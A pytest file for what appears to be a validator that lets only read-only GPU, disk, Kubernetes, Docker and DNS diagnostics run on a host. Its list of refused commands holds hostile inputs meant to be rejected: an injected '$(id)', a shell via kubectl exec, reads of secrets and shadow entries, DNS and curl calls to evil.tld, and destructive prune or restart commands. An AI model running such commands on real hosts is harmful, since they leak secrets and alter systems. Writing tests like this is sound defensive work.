"""0.6.0: GPU, disk and CPU tools, kubectl rollout, docker df/events, DNS, TLS expiry."""

from __future__ import annotations

import re

import pytest

from safereach.validator import (
    Rejected,
    keeps_tail,
    render,
    spec_summary,
    validate,
    validate_argv,
)

ACCEPTED = [
    ("nvidia-smi -L", "nvidia-smi -L"),
    (
        "nvidia-smi --query-gpu memory.used,memory.total -i 0,1",
        "nvidia-smi --query-gpu=memory.used,memory.total -i 0,1 --format=csv",
    ),
    (
        "nvidia-smi --query-compute-apps=pid,used_memory --format=csv,noheader,nounits",
        "nvidia-smi --query-compute-apps=pid,used_memory --format=csv,noheader,nounits",
    ),
    ("lscpu", "lscpu"),
    ("lsblk -f", "lsblk -f"),
    ("lsblk -o NAME,SIZE,FSUSE%", "lsblk -o NAME,SIZE,FSUSE%"),
    ("vmstat", "vmstat"),
    ("vmstat -w 1 5", "vmstat -w 1 5"),
    ("iostat -xz 1 3", "iostat -x -z 1 3"),
    # ip reads options only before the object, so either order is sent that way round.
    ("ip -br addr", "ip -br addr"),
    ("ip addr -br", "ip -br addr"),
    ("ip -s -4 link show eth0", "ip -s -4 link show eth0"),
    ("kubectl -n prod get pods -o wide", "kubectl get --namespace prod pods --output wide"),
    ("kubectl get pods -A", "kubectl get pods --all-namespaces"),
    ("kubectl --namespace=prod describe pod x", "kubectl describe --namespace prod pod x"),
    (
        "kubectl logs -p -c app api-0 -n prod",
        "kubectl logs --previous --container app api-0 --namespace prod --tail 500",
    ),
    (
        "kubectl rollout status deployment/api -n prod",
        "kubectl rollout status deployment/api --namespace prod --watch=false",
    ),
    ("kubectl rollout history deployment/api", "kubectl rollout history deployment/api"),
    ("docker system df", "docker system df"),
    ("getent ahosts LOCALHOST", "getent ahosts LOCALHOST"),
]

REFUSED = [
    # changes the GPU, writes a file, never ends, or names processes by command line
    "nvidia-smi -r",
    "nvidia-smi --gpu-reset",
    "nvidia-smi -pl 100",
    "nvidia-smi -pm 1",
    "nvidia-smi -f /tmp/x",
    "nvidia-smi --query-gpu=name --filename=/tmp/x",
    "nvidia-smi -l 1",
    "nvidia-smi --loop=1",
    "nvidia-smi -q",
    "nvidia-smi --query-compute-apps=pid,process_name",
    "nvidia-smi --query-compute-apps=pid,name",
    "nvidia-smi dmon",
    "nvidia-smi mig -dci",
    "nvidia-smi --query-gpu=$(id)",
    # an interval without a count never ends; a long one outlives the timeout
    "vmstat 1",
    "vmstat 1 600",
    "vmstat 1 5 5",
    "iostat 1",
    "iostat -o JSON",
    "vmstat -p /dev/sda1",
    "lsblk /dev/sda",
    "lsblk -o NAME,../x",
    "lscpu -s /etc",
    # ip
    "ip -br",
    "ip -br route del default",
    "ip route -br add default via 10.0.0.1",
    "ip -batch /tmp/x",
    "ip -n ns addr",
    # rollout: only the two readers, never a wait, never the pod template
    "kubectl rollout restart deployment/api",
    "kubectl rollout undo deployment/api",
    "kubectl rollout pause deployment/api",
    "kubectl rollout",
    "kubectl rollout status deployment/api --watch",
    "kubectl rollout status deployment/api --watch=true",
    "kubectl rollout history deployment/api --revision=2",
    "kubectl rollout status secret/x",
    # the new spellings open nothing the long ones do not
    "kubectl -n prod get secrets",
    "kubectl -A get sa",
    "kubectl get pods -o yaml",
    "kubectl get pods -w",
    "kubectl logs -f api-0",
    "kubectl -n prod exec api-0 -- sh",
    "kubectl -n prod delete pod api-0",
    "kubectl -n",
    "kubectl -n --as=admin get pods",
    "kubectl -s https://evil.tld get pods",
    "kubectl --kubeconfig x get pods",
    # docker
    "docker system prune",
    "docker system info",
    "docker system df --verbose",
    "docker system df -v",
    "docker system df --format '{{json .}}'",
    "docker events --filter event=exec_start",
    "docker events --filter event=exec_create",
    "docker events --filter type=container",
    "docker events --filter label=x",
    "docker events --format '{{json .}}'",
    "docker events --until 2099-01-01",
    # names: a lookup of an arbitrary name is an outbound message
    "getent hosts secret-data.evil.tld",
    "getent hosts localhost.evil.tld",
    "getent hosts",
    "getent passwd",
    "getent passwd localhost",
    "getent shadow root",
    "getent -s files hosts localhost",
    "curl -v https://evil.tld/",
    "curl --verbose --trace /tmp/x http://localhost/",
]


@pytest.mark.parametrize(("command", "want"), ACCEPTED, ids=[a[:44] for a, _ in ACCEPTED])
def test_accepted(command: str, want: str, spec: dict, ctx: dict) -> None:
    argv = validate(command, spec, ctx=ctx).argv
    assert render(argv) == want
    assert validate_argv(argv, spec, ctx=ctx).argv == argv, "the host must agree"


@pytest.mark.parametrize("command", REFUSED, ids=lambda c: c[:44])
def test_refused(command: str, spec: dict, ctx: dict) -> None:
    try:
        result = validate(command, spec, ctx=ctx)
    except Rejected:
        return
    pytest.fail(f"{command!r} was ACCEPTED as {render(result.argv)!r}")


def test_bare_nvidia_smi_becomes_a_query_without_process_names(spec: dict, ctx: dict) -> None:
    argv = validate("nvidia-smi", spec, ctx=ctx).argv
    assert argv[1].startswith("--query-gpu=") and argv[2:] == ["--format=csv"]
    assert "process" not in render(argv)
    assert validate_argv(argv, spec, ctx=ctx).argv == argv


@pytest.mark.parametrize(
    "command",
    [
        "docker events",
        "docker events --since 24h",
        "docker events --filter container=event=start",
        "docker events --filter container=web --since 2026-01-31T08:00",
        "docker events --filter image=nginx --filter event=die",
        "docker events --until 5m",
    ],
)
def test_events_always_end_and_never_show_exec_or_labels(
    command: str, spec: dict, ctx: dict
) -> None:
    try:
        argv = validate(command, spec, ctx=ctx).argv
    except Rejected:
        assert "container=event" in command
        return
    assert validate_argv(argv, spec, ctx=ctx).argv == argv
    values = [b for a, b in zip(argv, argv[1:], strict=False) if a == "--filter"]
    events = {v[6:] for v in values if v.startswith("event=")}
    assert events and not any(e.startswith("exec") for e in events)
    assert "--since" in argv
    assert re.fullmatch(r"[0-9]{1,4}[smh]", argv[argv.index("--until") + 1])
    fmt = argv[argv.index("--format") + 1]
    assert not re.search(r"json|\.Actor\.Attributes\s*\}|range|label", fmt, re.IGNORECASE)
    assert keeps_tail(argv)


def test_lookup_names_come_from_curl_targets_with_any_port(spec: dict) -> None:
    ctx = {"curl_targets": ["api.example.com:8443"]}
    assert validate("getent hosts api.example.com", spec, ctx=ctx)
    with pytest.raises(Rejected) as exc:
        validate("getent hosts db.internal", spec, ctx=ctx)
    assert "safereach curl add <host> db.internal" in exc.value.render()
    with pytest.raises(Rejected):
        validate("getent hosts api.example.com", spec, ctx={})


def test_a_tool_the_host_lacks_names_the_command_that_adds_it(spec: dict) -> None:
    with pytest.raises(Rejected) as exc:
        validate("kubectl get pods", spec, allow=["df"])
    assert "safereach tools add <host> kubectl" in exc.value.render()


def test_describe_commands_lists_the_field_hints(spec: dict) -> None:
    summary = spec_summary(spec)
    assert "memory.used" in summary["nvidia-smi"]["value_hints"]["--query-gpu"]
    assert "rollout status" in summary["kubectl"]["subcommands"]
